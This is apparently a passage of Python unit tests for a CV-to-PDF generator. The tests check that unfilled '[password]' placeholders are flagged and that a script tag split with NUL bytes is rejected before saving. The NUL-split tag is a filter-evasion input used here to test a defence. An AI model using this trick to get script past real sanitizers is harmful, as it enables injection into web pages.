    def test_the_check_fails_when_the_pdf_was_made_before_the_value_was_asked_for(self) -> None:
        cfg = self.cfg | {"elevator_pitch": "[password]"}
        body = "<h2>Work</h2><p>[password]</p>"
        said = self.failures(body, cfg, "Work [pass\nword]")
        self.assertEqual(len(said), 1, said)
        self.assertIn("CV: the PDF says [password] where its value belongs", said[0])
        self.assertTrue(said[0].endswith("makes the PDF again."))
        self.assertEqual(self.failures(body, cfg, f"Work {VALUE}"), [])

    def test_a_nul_never_hides_a_page_element_from_the_check_before_saving(self) -> None:
        with self.assertRaises(draft.DraftError):
            draft.cv_html(self.cfg, "Acme", "<h2>Work</h2><scr\x00ipt>x</script\x00>")
